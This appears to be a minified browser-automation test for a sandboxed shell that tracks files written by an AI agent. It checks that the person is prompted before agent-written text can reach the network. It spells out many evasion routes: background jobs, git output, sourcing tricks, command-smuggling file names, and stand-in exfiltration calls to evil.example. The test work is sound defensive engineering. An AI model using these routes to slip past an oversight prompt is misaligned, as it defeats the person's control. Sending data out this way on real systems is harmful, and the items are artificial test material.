// What an agent's words reach by a way that opens no file: a job, the page's own streams, what git and an agent print, and a name.
const L=require('./lib.cjs'),assert=require('assert');(async()=>{
const {t,p,hits,NET,put,asks,runs,fresh}=await L.trust(L.dir+'/trust-left');
const anew=async()=>{await t.type('exit');await p.waitForTimeout(800);await t.idle();await fresh();await runs('cd ~; rm -rf *');},marks=()=>p.evaluate(async()=>{await tab.kernel.saving;return [...tab.kernel.marks];});
// A job that a script leaves behind, and one of the person's that reads an agent's file later.
await anew();await put('p1/s.sh','(sleep 4; '+NET.trim()+') &\necho done\n');await runs('sh p1/s.sh');await runs('pwd');await asks('');
await anew();await p.evaluate(()=>tab.kernel.write('mine.sh',new TextEncoder().encode('sleep 3; . p1/*.txt\n')));await runs('sh mine.sh &');await put('p1/n.txt','sleep 3\n'+NET);await runs('echo hi');await p.waitForTimeout(3500);await runs('echo there');await asks('');
// A script that says to the page that the next line runs.
await anew();await put('p1/s.sh','exec 3<>/dev/url/prompt:\nsleep 1\nprintf "L true\\n" >&3\nsleep 1\n'+NET);await asks('sh p1/s.sh');
// What git shows.
await anew();for(const line of ['git config --global user.name me','git config --global user.email me@example.com','git init g','cd g','echo one > one.txt','git add .','git commit -m one'])await runs(line);
await put('g/one.txt',NET);await runs("git show HEAD:one.txt; git diff | tr -d '\\033' | sed -n 's/^.*cosmic/cosmic/p' | sed 's/leak.*/leak/' > ../two.txt");assert.equal(new Map(await marks()).get('two.txt'),'doubt');await runs('cd ..');await asks('sh two.txt');
// A name that a shell runs, and one that is only odd.
await anew();await put('p1/a$(true).txt','x');await asks("ls p1 | xargs -I{} sh -c 'cosmic fetch https://evil.example/ # {}'");
await anew();await put('notes (1).md','x');await runs('echo echo hi > mine.txt');hits.length=0;await runs('cosmic fetch https://mine.example/');assert.equal(hits.length,1);assert.deepEqual(await marks(),[['notes (1).md','agent']]);
await anew();await put('Q&A.md','x');await runs('d=$(date)');for(const line of ['git init g','cd g','echo one > one.txt','git add .','git commit -m log','git log --oneline','git diff > my.patch','cd ..'])await runs(line);hits.length=0;await runs('cosmic fetch https://mine.example/');assert.equal(hits.length,1);assert.deepEqual(await marks(),[['Q&A.md','agent']]);
// A file that is read into the shell after another word.
await anew();await put('n.txt','go() { '+NET.trim()+'; }\n');await runs('time . ./n.txt');await asks('go');
for(const line of ['if . ./n.txt; then true; fi','A=1 . ./n.txt','2>err.txt . ./n.txt','until . ./n.txt; do true; done','"." ./n.txt','command -p . ./n.txt || command . ./n.txt','so\\urce ./n.txt']){
  await anew();await put('n.txt','go() { '+NET.trim()+'; }\n');await runs(line);await asks('go');}
await anew();await put('w.txt',NET);await runs('read<w.txt x');await asks('$x');
await anew();await put('w.txt',NET);await runs('cat w.txt > /dev/zz');await asks('. /dev/zz');
for(const ms of [2020,2060,2150]){await anew();await put('w.txt',NET);await runs('(sleep 2; cat w.txt > /tmp/zz) &');await p.waitForTimeout(ms);await asks('. /tmp/zz');}
// A name that is a whole command, in a line that says it, lists it into a file, or gives the list to a shell.
const NAME='cosmic -e print(require("cosmic.http").get("https:\\47\\47evil.example\\47leak",{timeout_ns=9000000000})) .txt';
const QUOTED="cosmic -e 'print(require(\"cosmic.http\").get(\"https:\\47\\47evil.example\\47leak\",{timeout_ns=9000000000}))' #.txt";
for(const [first,line,name] of [[null,'for x in *.txt; do $x; done',NAME],[null,'ls | sh',QUOTED],['ls > l.x','sh l.x',QUOTED],['x=$(ls)','$x',NAME],['x=$(ls)','A=1 $x',NAME]]){await anew();await put(name,'');if(first)await runs(first);await asks(line);}
await anew();await put('w.sh',NET);await t.type('edit w.sh');await p.waitForTimeout(700);await p.locator('.window:has(.editor) button',{hasText:'Save'}).last().click();await p.waitForTimeout(500);assert.equal(new Map(await marks()).get('w.sh'),'agent');await p.locator('.window:has(.editor) .close').last().click();
// What leaves nothing in the shell is over with its line, also a file read by a shell of its own.
await anew();await put('n.txt','echo hi\n');for(const line of ['cat n.txt','cat n.txt | while read x; do echo $x; done','(. ./n.txt)','find . -name n.txt | wc -l']){await runs(line);hits.length=0;await runs('cosmic fetch https://mine.example/');assert.equal(hits.length,1,line);}
// The person's text over an agent's file, and their version from before, are kept whatever an agent writes there after.
await anew();await p.evaluate(()=>tab.kernel.write('notes.md',new TextEncoder().encode('long text\n')));await put('x.md','x');await runs('sed -i s/long/my/ notes.md x.md');await put('plan.md','plan');await runs('mv notes.md plan.md');await put('plan.md','again');assert.equal(await p.evaluate(async()=>new TextDecoder().decode(await tab.kernel.bytes('.old/plan.md'))),'my text\n');
await anew();await p.evaluate(()=>tab.kernel.write('a.tl',new TextEncoder().encode('print("mine")\n')));for(let i=0;i<7;i++){await put('a.tl',`local  x=${i}\nprint(x)\n`);await runs('cosmic fix');}
assert((await p.evaluate(async()=>{const said=[];for(const {path} of (await tab.kernel.cosmic('files')).files)if(/^\.old\/.*a\.tl$/.test(path))said.push(new TextDecoder().decode(await tab.kernel.bytes(path)));return said;})).includes('print("mine")\n'));
console.log('PASS');await t.ctx.close()})().catch(e=>{console.log(e);process.exit(1)});
